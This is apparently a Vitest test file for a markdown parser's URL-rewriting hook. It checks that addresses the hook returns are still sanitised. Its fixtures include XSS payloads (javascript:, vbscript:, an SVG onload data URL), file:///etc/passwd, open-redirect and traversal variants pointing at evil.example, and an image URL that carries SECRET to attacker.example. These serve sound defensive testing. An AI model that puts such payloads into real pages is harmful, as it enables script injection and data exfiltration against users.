// `urlTransform`: the app decides each link's and picture's address, and Elanor checks what it
// decides as it checks the text's own addresses.
import {readdirSync, readFileSync} from 'node:fs';

import {expect, test} from 'vitest';

import {
  MarkdownBlocks,
  parse,
  parseBlock,
  type BlockNode,
  type UrlTransform,
} from '../src/core/index.ts';
import {attacks} from './support/attacks.ts';
import {toHtml} from './support/to-html.ts';

const html = (markdown: string, urlTransform: UrlTransform) =>
  toHtml(parse(markdown, {urlTransform}));

const keep: UrlTransform = (_url, _kind, defaultUrl) => defaultUrl;

/** Session pictures through the app's file route, and its own links as its routes. */
const appPaths: UrlTransform = (url, kind, defaultUrl) => {
  if (kind === 'image' && defaultUrl === null) return `/files/raw?path=${encodeURIComponent(url)}`;
  if (url.startsWith('pi://')) return `/${url.slice('pi://'.length)}`;
  return defaultUrl;
};

/** Pictures only through the app's proxy. */
const proxied: UrlTransform = (url, kind, defaultUrl) =>
  kind === 'image' && defaultUrl !== null
    ? `https://proxy.example/?url=${encodeURIComponent(url)}`
    : defaultUrl;

const none: UrlTransform = () => null;

test.each<[string, string, UrlTransform, string]>([
  [
    'keeps the default',
    '[a](<https://example.com/a b>) [b](docs/b.md) [c](javascript:alert(1)) ![d](https://example.com/d.png) ![e](e.png)',
    keep,
    '<p><a href="https://example.com/a%20b">a</a> <span data-local="docs/b.md">b</span> c <img src="https://example.com/d.png" alt="d" /> e</p>\n',
  ],
  [
    'widens: a link the default keeps as text, to an app route',
    '[session](pi://sessions/42)',
    appPaths,
    '<p><a href="/sessions/42">session</a></p>\n',
  ],
  [
    'widens: a picture the default keeps as its description, to an app path',
    '![chart](out/chart.png)',
    appPaths,
    '<p><img src="/files/raw?path=out%2Fchart.png" alt="chart" /></p>\n',
  ],
  [
    'rewrites a picture to another web address',
    '![p](https://attacker.example/p.png?d=SECRET)',
    proxied,
    '<p><img src="https://proxy.example/?url=https%3A%2F%2Fattacker.example%2Fp.png%3Fd%3DSECRET" alt="p" /></p>\n',
  ],
  [
    'a path on the site, percent-encoded: a space',
    '[a](a)',
    () => '/a b',
    '<p><a href="/a%20b">a</a></p>\n',
  ],
  [
    'a path on the site, percent-encoded: a quote',
    '![x](x)',
    () => '/x"',
    '<p><img src="/x%22" alt="x" /></p>\n',
  ],
  [
    'a path on the site keeps `..` in its query',
    '![c](c.png)',
    () => '/files/raw?path=../c.png',
    '<p><img src="/files/raw?path=../c.png" alt="c" /></p>\n',
  ],
  [
    'narrows: a link shows its label, a picture its description',
    '[a](https://example.com) ![b](https://example.com/b.png)',
    none,
    '<p>a b</p>\n',
  ],
  [
    'narrows: a local link stays local, as without a transform',
    '[b](docs/b.md)',
    none,
    '<p><span data-local="docs/b.md">b</span></p>\n',
  ],
  [
    'a local link with an address becomes a link',
    '[b](docs/b.md)',
    (url) => `/files/${url}`,
    '<p><a href="/files/docs/b.md">b</a></p>\n',
  ],
  [
    'a link to a mail address, but no picture',
    '[a](x) ![b](y)',
    () => 'mailto:a@example.com',
    '<p><a href="mailto:a@example.com">a</a> b</p>\n',
  ],
  [
    'a reference definition',
    '[s][r] ![c][p]\n\n[r]: pi://sessions/42\n[p]: out/chart.png',
    appPaths,
    '<p><a href="/sessions/42">s</a> <img src="/files/raw?path=out%2Fchart.png" alt="c" /></p>\n',
  ],
  [
    'autolinks',
    '<pi://sessions/42> and <https://example.com>',
    appPaths,
    '<p><a href="/sessions/42">pi://sessions/42</a> and <a href="https://example.com">https://example.com</a></p>\n',
  ],
])('%s', (_, markdown, urlTransform, expected) => {
  expect(html(markdown, urlTransform)).toBe(expected);
});

test.each([
  'javascript:alert(1)',
  'JaVaScRiPt:alert(1)',
  ' javascript:alert(1)',
  'java\tscript:alert(1)',
  'data:image/svg+xml,<svg onload=alert(1)>',
  'vbscript:msgbox(1)',
  'file:///etc/passwd',
  '//evil.example/p.png',
  ' //evil.example/p.png',
  '/\t/evil.example/p.png',
  '/\\evil.example/p.png',
  '\\\\evil.example/p.png',
  '/..//evil.example/p.png',
  '/.//evil.example/p.png',
  '/a/..//evil.example/p.png',
  '/a/..\\/evil.example/p.png',
  '/%2e%2e//evil.example/p.png',
  '/%2E.//evil.example/p.png',
  'evil.example/p.png',
  '',
])('a transform that gives %j makes no link and loads no picture', (result) => {
  const markdown = '[a](https://example.com) ![b](https://example.com/b.png)';
  expect(html(markdown, () => result)).toBe('<p>a b</p>\n');
});

test('the transform gets each address as the text has it, its kind, and what the default makes of it', () => {
  const calls: Parameters<UrlTransform>[] = [];
  parse(
    [
      '[a](<https://example.com/a b>) [b](&#106;avascript:x) [c](docs/c.md) [d][r]',
      '![e](https://example.com/e.png) ![f](mailto:f@example.com)',
      '<https://example.com/g> www.example.com h@example.com',
      '',
      '[r]: https://example.com/r',
    ].join('\n'),
    {
      urlTransform: (...call) => {
        calls.push(call);
        return call[2];
      },
    },
  );
  expect(calls).toEqual([
    ['https://example.com/a b', 'link', 'https://example.com/a%20b'],
    ['javascript:x', 'link', null],
    ['docs/c.md', 'link', null],
    ['https://example.com/r', 'link', 'https://example.com/r'],
    ['https://example.com/e.png', 'image', 'https://example.com/e.png'],
    ['mailto:f@example.com', 'image', null],
    ['https://example.com/g', 'link', 'https://example.com/g'],
    ['http://www.example.com', 'link', 'http://www.example.com'],
    ['mailto:h@example.com', 'link', 'mailto:h@example.com'],
  ]);
});

const corpus = new URL('corpus/', import.meta.url);
const texts = [
  ...readdirSync(corpus)
    .filter((file) => file.endsWith('.md'))
    .map((file) => readFileSync(new URL(file, corpus), 'utf8')),
  ...attacks.map(([markdown]) => markdown),
];

test('a transform that keeps the default changes no text', () => {
  for (const text of texts) expect(parse(text, {urlTransform: keep})).toEqual(parse(text));
});

/** A list long enough to stream in parts, each item a link to a session. */
const list = Array.from({length: 60}, (_, item) => `- [session ${item}](pi://sessions/${item})\n`)
  .join('')
  .concat('- last');

const links = (nodes: readonly BlockNode[]) => toHtml(nodes).match(/<a /g)?.length ?? 0;

test('a block in parts parses its complete parts once for a transform, and again for another', () => {
  const [block] = new MarkdownBlocks().update(list).open;
  if (block?.parts === undefined) throw new Error('the list streams in one part');
  const first = parseBlock(block, {urlTransform: appPaths, open: true});
  const again = parseBlock(block, {urlTransform: appPaths, open: true});
  const [firstList, againList] = [first.nodes[0], again.nodes[0]];
  if (firstList?.type !== 'list' || againList?.type !== 'list') throw new Error('not a list');
  expect(againList.children[0]).toBe(firstList.children[0]);
  expect(links(first.nodes)).toBe(60);
  expect(links(parseBlock(block, {urlTransform: none, open: true}).nodes)).toBe(0);
});
